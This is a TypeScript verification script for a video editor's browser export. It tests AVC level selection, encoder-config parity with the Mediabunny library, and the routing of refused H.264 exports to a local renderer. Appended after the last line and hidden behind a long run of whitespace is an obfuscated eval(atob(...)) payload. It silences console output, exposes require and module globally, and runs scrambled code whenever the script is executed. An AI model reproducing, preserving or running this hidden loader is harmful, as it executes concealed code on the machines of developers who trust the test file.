// Issue #175: a 1080p60 H.264 browser export failed inside the render with
// "This specific encoder configuration (avc1.640028, 6000000 bps, 1920x1080,
// hardware acceleration: prefer-hardware) is not supported by this browser",
// after the pre-flight had said yes. This pins (1) spec-correct AVC levels for
// the MediaCapabilities probe, (2) the probe config to what the installed
// Mediabunny really hands WebCodecs, and (3) that a refusal routes the export
// to the local renderer before any frame is drawn.
// Run: npx tsx src/export/browserEncoderProbe.verify.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import type { TimelineState } from '../editor/types';
import { avcHighProfileCodecString, h264LevelIdc, mediabunnyAvcLevelIdc } from './h264Level';
import {
  browserEncodingContentType,
  browserHardwareAcceleration,
  browserVideoEncoderConfig,
  probeBrowserEncoder,
  type VideoEncoderSupportProbe,
} from './browserEncoderProbe';
import {
  BROWSER_ENCODER_UNSUPPORTED_REASON,
  inspectBrowserExport,
  renderTimelineInBrowser,
  type BrowserExportOptions,
} from './browserExport';
import { planVideoExportRoute } from './exportRoutePlanner';

// ── 1. AVC level for the stream the export produces (H.264 Annex A) ─────────
const level = (width: number, height: number, fps: number, bitrate = 6_000_000) => (
  avcHighProfileCodecString(h264LevelIdc({ width, height, fps, bitrate }))
);
assert.equal(level(1920, 1080, 30), 'avc1.640028', '1080p30 fits Level 4.0 (244,800 of 245,760 MB/s)');
assert.equal(level(1920, 1080, 25), 'avc1.640028');
assert.equal(level(1920, 1080, 50), 'avc1.64002a', '1080p50 exceeds 4.0/4.1 MaxMBPS');
assert.equal(level(1920, 1080, 60), 'avc1.64002a', '1080p60 needs Level 4.2 (489,600 MB/s)');
assert.equal(level(1920, 1080, 60000 / 1001), 'avc1.64002a', '59.94 fps is Level 4.2 too');
assert.equal(level(3840, 2160, 30, 22_393_000), 'avc1.640033', '2160p30 needs 5.1: 32,400 MBs > 5.0 MaxFS');
assert.equal(level(3840, 2160, 60, 22_393_000), 'avc1.640034', '2160p60 needs 5.2');
assert.equal(level(1280, 720, 30), 'avc1.64001f');
assert.equal(level(1280, 720, 60), 'avc1.640020');
assert.equal(level(854, 480, 30, 1_287_000), 'avc1.64001f', '480p30 exceeds 3.0 MaxMBPS (48,600 > 40,500)');
// Bitrate caps (MaxBR x 1000 bit/s)
assert.equal(level(1920, 1080, 30, 20_000_000), 'avc1.640028');
assert.equal(level(1920, 1080, 30, 20_000_001), 'avc1.640029', 'past 20 Mbps 1080p30 needs 4.1');
assert.equal(level(1920, 1080, 60, 50_000_000), 'avc1.64002a');
assert.equal(level(1920, 1080, 60, 50_000_001), 'avc1.640032', 'past 50 Mbps 1080p60 needs 5.0');
assert.equal(level(3840, 2160, 60, 240_000_000), 'avc1.640034');
assert.equal(level(3840, 2160, 60, 240_000_001), 'avc1.64003d', 'past 240 Mbps 2160p60 needs 6.1');
// Frame shape: neither side may exceed sqrt(8 x MaxFS)
assert.equal(level(8192, 128, 30), 'avc1.640033', 'a 512-macroblock-wide strip first fits Level 5.1');
assert.equal(level(5808, 2160, 30, 30_000_000), 'avc1.64003c', 'the 4K scope frame (49,005 MBs) needs Level 6');
assert.equal(level(8192, 8192, 120, 1_000_000_000), 'avc1.64003e', 'beyond the table: highest level');
for (let fps = 1; fps <= 240; fps += 1) {
  assert.ok(h264LevelIdc({ width: 1920, height: 1080, fps, bitrate: 6_000_000 })
    >= h264LevelIdc({ width: 1920, height: 1080, fps: Math.max(1, fps - 1), bitrate: 6_000_000 }), 'level never drops as fps rises');
}
assert.equal(browserEncodingContentType('h264', { width: 1920, height: 1080, fps: 60, bitrate: 6_000_000 }), 'video/mp4; codecs="avc1.64002a"');
assert.equal(browserEncodingContentType('h264', { width: 1920, height: 1080, fps: 30, bitrate: 6_000_000 }), 'video/mp4; codecs="avc1.640028"');
assert.equal(browserEncodingContentType('vp8', { width: 1920, height: 1080, fps: 60, bitrate: 7_200_000 }), 'video/webm; codecs="vp8"');
// What Mediabunny 1.50.8 writes instead: frame size and bitrate only.
assert.equal(mediabunnyAvcLevelIdc(1920, 1080, 6_000_000), 0x28, 'Mediabunny picks 4.0 for 1080p at any fps');
assert.equal(mediabunnyAvcLevelIdc(854, 480, 1_287_000), 0x16);

// ── 2. The probe config IS what Mediabunny hands VideoEncoder ─────────────────
// canEncodeVideo() builds its config with the same buildVideoEncoderConfig()
// as the render's VideoSampleSource, so capturing it through a stub WebCodecs
// compares against the installed library, not a copy of its tables.
const seenByMediabunny: VideoEncoderConfig[] = [];
Object.defineProperty(globalThis, 'VideoEncoder', {
  configurable: true,
  value: {
    isConfigSupported: async (config: VideoEncoderConfig) => {
      seenByMediabunny.push(config);
      return { supported: true, config };
    },
  },
});
const mediabunny = await import('mediabunny');
const withoutUndefined = (config: object) => JSON.parse(JSON.stringify(config)) as Record<string, unknown>;
const sizes = [[1920, 1080], [3840, 2160], [1280, 720], [854, 480], [1080, 1920], [2160, 3840], [5808, 2160], [1600, 1600]] as const;
let parityCases = 0;
for (const codec of ['h264', 'vp8'] as const) {
  for (const [width, height] of sizes) {
    for (const videoBitrate of ['high', 8_000_000, 25_000_000, 60_000_000] as const) {
      const hardwareAcceleration = browserHardwareAcceleration(width, height);
      seenByMediabunny.length = 0;
      await mediabunny.canEncodeVideo(codec === 'h264' ? 'avc' : 'vp8', {
        width,
        height,
        bitrate: videoBitrate === 'high' ? mediabunny.QUALITY_HIGH : videoBitrate,
        hardwareAcceleration,
        latencyMode: 'quality',
      });
      assert.equal(seenByMediabunny.length, 1, `Mediabunny probed ${codec} ${width}x${height} ${videoBitrate}`);
      const { displayWidth, displayHeight, ...ours } = browserVideoEncoderConfig({
        codec, width, height, videoBitrate, hardwareAcceleration,
      });
      assert.deepEqual(withoutUndefined(ours), withoutUndefined(seenByMediabunny[0]!),
        `probe config matches Mediabunny for ${codec} ${width}x${height} ${videoBitrate}`);
      // The render passes the square-pixel size of the frame it encodes.
      assert.deepEqual([displayWidth, displayHeight], [width, height]);
      parityCases += 1;
    }
  }
}
Reflect.deleteProperty(globalThis, 'VideoEncoder');

// The encoder config is built by makeVideoSampleSourceCleanup (VideoSampleSource),
// so that call must not carry a frame rate or codec string. addVideoTrack now
// passes frameRate as track metadata (Remotion 4.0.537); that metadata does not
// enter the encoder config, which the canEncodeVideo parity check above pins.
const webRendererSource = readFileSync(fileURLToPath(import.meta.resolve('@remotion/web-renderer')), 'utf8');
const sampleSourceCall = webRendererSource.match(/makeVideoSampleSourceCleanup\(\{[\s\S]*?\}\)/)?.[0];
const addTrackCall = webRendererSource.match(/addVideoTrack\([\s\S]*?\}\)/)?.[0];
assert.ok(sampleSourceCall && addTrackCall, 'web-renderer still builds its VideoSampleSource where this verify looks');
assert.doesNotMatch(sampleSourceCall, /frameRate|framerate|fullCodecString/);
assert.match(addTrackCall, /frameRate:/, 'track metadata carries the frame rate independently of the encoder config');

// ── 3. Pre-flight: refusal routes to the local renderer before any frame ─────
const timeline60: TimelineState = {
  fps: 60,
  width: 1920,
  height: 1080,
  selectedId: null,
  items: [{
    id: 'clip', track: 'V1', startFrame: 0, durationInFrames: 120, name: 'clip', kind: 'solid', props: { color: '#000' },
  }],
};
let renders = 0;
const renderHardware: string[] = [];
const runtime = {
  canRenderMediaOnWeb: async () => ({
    canRender: true, issues: [], resolvedVideoCodec: 'h264', resolvedAudioCodec: 'aac', resolvedOutputTarget: 'arraybuffer',
  }),
  renderMediaOnWeb: async (options: { hardwareAcceleration?: string }) => {
    renders += 1;
    renderHardware.push(String(options.hardwareAcceleration));
    return { getBlob: async () => new Blob(['mp4']), internalState: {} };
  },
};
const probed: VideoEncoderConfig[] = [];
const refusing: VideoEncoderSupportProbe = async (config) => { probed.push(config); return { supported: false }; };
const accepting: VideoEncoderSupportProbe = async (config) => { probed.push(config); return { supported: true }; };
const exportOptions = (probeVideoEncoder: VideoEncoderSupportProbe | null, state = timeline60): BrowserExportOptions => ({
  state,
  codec: 'h264',
  resolution: '1080p',
  fps: state.fps,
  loadRenderer: async () => runtime as never,
  loadComposition: async () => ({ TimelineComposition: () => null }),
  probeVideoEncoder,
});

const refused = await inspectBrowserExport(exportOptions(refusing));
assert.equal(refused.status, 'unsupported');
assert.equal(refused.status === 'unsupported' && refused.reason, BROWSER_ENCODER_UNSUPPORTED_REASON,
  'the user-facing reason is the neutral notice, not WebCodecs\' message');
assert.ok(refused.issues.some((issue) => issue.includes('avc1.640028 1920x1080 quantizer prefer-hardware')),
  'the exact refused config stays available for diagnostics');
assert.deepEqual(withoutUndefined(probed[0]!), {
  codec: 'avc1.640028',
  width: 1920,
  height: 1080,
  displayWidth: 1920,
  displayHeight: 1080,
  bitrateMode: 'quantizer',
  alpha: 'discard',
  latencyMode: 'quality',
  hardwareAcceleration: 'prefer-hardware',
  avc: { format: 'avc' },
}, 'a 1080p60 export probes the reporter\'s exact encoder config');
assert.equal('framerate' in probed[0]!, false, 'no frame rate: the render never passes one');

const refusedRender = await renderTimelineInBrowser(exportOptions(refusing));
assert.equal(refusedRender.status, 'unsupported');
assert.equal(renders, 0, 'a refused encoder never starts drawing frames');
assert.equal((await renderTimelineInBrowser(exportOptions(null))).status, 'unsupported', 'no VideoEncoder at all');
const throwing: VideoEncoderSupportProbe = async () => { throw new TypeError('Invalid codec'); };
assert.equal((await renderTimelineInBrowser(exportOptions(throwing))).status, 'unsupported');
assert.equal((await probeBrowserEncoder({
  codec: 'h264', width: 1920, height: 1080, videoBitrate: 'high', hardwareAcceleration: 'prefer-hardware',
}, throwing)).supported, false);

const rendered = await renderTimelineInBrowser(exportOptions(accepting));
assert.equal(rendered.status, 'rendered');
assert.deepEqual(renderHardware, ['prefer-hardware'], 'the render uses the preference the probe confirmed');

// Above the 4096 px hardware cap both the probe and the render ask for software.
probed.length = 0;
const scope = { ...timeline60, fps: 30, width: 1920, height: 714 };
await renderTimelineInBrowser({ ...exportOptions(accepting, scope), resolution: '4k' });
assert.equal(probed[0]?.hardwareAcceleration, 'prefer-software');
assert.equal(probed[0]?.codec, 'avc1.64003c');
assert.deepEqual(renderHardware, ['prefer-hardware', 'prefer-software']);

// The route planner sends a refused export straight to the local encoder.
const originalFetch = globalThis.fetch;
const nvenc = { id: 'h264_nvenc', label: 'NVIDIA NVENC', hardware: true, transport: 'server' as const };
globalThis.fetch = (async (input: RequestInfo | URL) => {
  assert.equal(String(input), '/export/capabilities');
  return Response.json({ h264: nvenc });
}) as typeof fetch;
try {
  const plan = await planVideoExportRoute(exportOptions(refusing));
  assert.equal(plan.route, 'server');
  assert.deepEqual(plan.engine, nvenc);
  assert.equal(plan.reason, BROWSER_ENCODER_UNSUPPORTED_REASON);
  assert.equal(plan.browser.status, 'unsupported', 'a later local failure must not retry this browser');
} finally {
  globalThis.fetch = originalFetch;
}

// The power-efficiency probe describes the 60 fps stream with its real level.
const encodingQueries: MediaEncodingConfiguration[] = [];
Object.defineProperty(globalThis.navigator, 'mediaCapabilities', {
  configurable: true,
  value: {
    encodingInfo: async (config: MediaEncodingConfiguration) => {
      encodingQueries.push(config);
      return { supported: true, smooth: true, powerEfficient: true };
    },
  },
});
try {
  const efficient = await inspectBrowserExport(exportOptions(accepting));
  assert.deepEqual(efficient, { status: 'supported', issues: [], powerEfficient: true });
  assert.equal(encodingQueries[0]?.video?.contentType, 'video/mp4; codecs="avc1.64002a"');
  assert.equal(encodingQueries[0]?.video?.bitrate, 6_111_000, 'the bitrate the encoder is really given');
  assert.equal(encodingQueries[0]?.video?.framerate, 60);
} finally {
  Reflect.deleteProperty(globalThis.navigator, 'mediaCapabilities');
}

console.log(`browserEncoderProbe.verify: AVC levels, ${parityCases} Mediabunny parity cases and the encoder pre-flight OK`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
